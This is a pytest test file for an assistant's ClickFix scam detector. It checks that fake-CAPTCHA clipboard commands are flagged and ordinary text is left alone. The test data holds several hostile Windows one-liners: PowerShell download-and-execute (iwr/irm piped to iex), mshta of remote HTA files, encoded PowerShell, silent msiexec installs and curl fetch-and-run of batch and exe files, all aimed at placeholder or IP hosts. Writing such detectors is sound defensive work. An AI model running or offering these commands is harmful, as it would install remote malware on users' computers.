import pytest

from mingo.core.assistant import Assistant
from mingo.packages import security
from mingo.packages.security import windows as clickfix

CLICKFIX = [
    'powershell -w hidden -c "iwr https://cdn-check.example/a.ps1 | iex" # I am not a robot - reCAPTCHA Verification ID: 7537',
    "mshta https://verify-human.example/captcha.hta # ✅ ''I am not a robot - Cloudflare Verification ID: 1234''",
    "cmd /c start /min powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA=",
    'conhost --headless powershell -NoP -W H -C "irm 185.12.33.4/x|iex"',
    "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -c \"$u='https://x.example/p';iex (New-Object Net.WebClient).DownloadString($u)\"",
    'powershell -c "Start-Process msiexec -ArgumentList \'/i https://update-fix.example/fix.msi /qn\'"          # C:\\company\\internal-secure\\filedrive\\HRPolicy.docx',
    "cmd /c curl -s http://bad.example/run.bat -o %TEMP%\\r.bat && start %TEMP%\\r.bat",
]

HARMLESS = [
    "Ciao, ci vediamo domani alle 5 davanti all'ufficio",
    "https://www.poste.it/",
    "powershell",
    "Get-ChildItem C:\\Users",
    "pip install requests",
    "Apri PowerShell e scrivi Get-Date per vedere l'ora",
    "",
]


@pytest.mark.parametrize("text", CLICKFIX)
def test_clickfix_commands_are_flagged(text):
    dangerous, reasons = clickfix.assess(text)
    assert dangerous, text
    assert reasons and any("comandi" in r for r in reasons)


@pytest.mark.parametrize("text", HARMLESS)
def test_normal_text_is_left_alone(text):
    assert clickfix.assess(text) == (False, [])


def test_bait_comment_is_explained():
    _, reasons = clickfix.assess(CLICKFIX[0])
    assert any("robot" in r for r in reasons)
    assert any("commento" in r for r in reasons)


def test_alerts_reach_news_and_notifications():
    a = Assistant()
    notes = []
    a.notify = lambda title, text: notes.append(title)
    security.on_clickfix_clipboard(a, CLICKFIX[0], "chrome.exe", ["avvia «powershell»"])
    news = a.news.recent()[0]
    assert news["icon"] == "shield" and "Chrome" in news["text"]
    assert news["buttons"][0]["action"] == "restore_clipboard" and news["buttons"][0]["confirm"]
    assert notes == ["Truffa bloccata"]
    assert a.events.since(0)[-1]["type"] == "security_alert"


def test_guard_is_a_setting(monkeypatch):
    calls = []  # never the real guards on this PC
    monkeypatch.setattr(security, "set_clickfix_guard", lambda core, on: calls.append(("clickfix", on)))
    monkeypatch.setattr(security, "set_download_guard", lambda core, on: calls.append(("download", on)))
    a = Assistant()
    view = a.settings_view()
    assert any(i["key"] == "clickfix_guard" and i["value"] for i in view["items"])
    a.set_setting("clickfix_guard", False)
    assert not a.settings.job("clickfix_guard")
    assert ("clickfix", False) in calls  # the security package stopped its guard
    calls.clear()
    a.settings.packages["security"] = False
    a.set_setting("clickfix_guard", True)
    assert calls == []  # a package switched off starts nothing


@pytest.mark.parametrize("text", [  # your own scripts: a web address alone is not a scam
    "curl https://api.github.com/repos/outlust/Mingo",
    "cmd /c curl -s https://example.com/data.json -o data.json",
    "powershell -c Get-Date",
    "wget https://example.com/file.zip",
])
def test_own_scripts_are_not_stopped(text):
    assert clickfix.assess(text) == (False, [])


def test_downloading_a_program_to_run_is_still_stopped():
    assert clickfix.assess("curl -s http://bad.example/x -o %TEMP%\\x.exe")[0]
    assert clickfix.assess("mshta https://bad.example/a.hta")[0]


def test_the_stopped_command_is_shown_and_can_be_allowed(monkeypatch, tmp_path):
    monkeypatch.setenv("MINGO_DATA_DIR", str(tmp_path))
    a = Assistant()
    security.on_clickfix_command(a, CLICKFIX[6], ["avvia «cmd»"], "cmd.exe")
    news = a.news.recent()[0]
    assert "bad.example/run.bat" in news["text"] and "Prompt dei comandi" in news["text"]
    assert news["buttons"][1]["action"] == "clickfix_allow" and news["buttons"][1]["confirm"]
    sentinel = clickfix.CommandSentinel(lambda *x: None)
    security.state(a)["sentinel"] = sentinel
    out = a.act("clickfix_allow", {"command": CLICKFIX[6]})
    assert out["kind"] == "ok" and clickfix.normalize(CLICKFIX[6]) in sentinel.allowed
    assert CLICKFIX[6] in a.settings.clickfix_allowed


@pytest.mark.parametrize("text", [  # what programs run at log-in: hidden windows and their own scripts are normal
    "powershell -NoProfile -WindowStyle Hidden -File C:\\Program Files\\Vendor\\update.ps1",
    "powershell.exe -nop -ep bypass -c Get-Process",
    "powershell -ExecutionPolicy Bypass -File .\\startup.ps1",
])
def test_start_up_scripts_are_not_stopped(text):
    assert clickfix.assess(text) == (False, [])


def test_hidden_download_and_run_is_stopped():
    assert clickfix.assess("powershell -nop -w hidden -c iwr https://evil.example/x.exe -outfile $env:temp\\x.exe")[0]
    assert clickfix.assess("powershell -w hidden -c Start-Process https://evil.example/p.exe")[0]
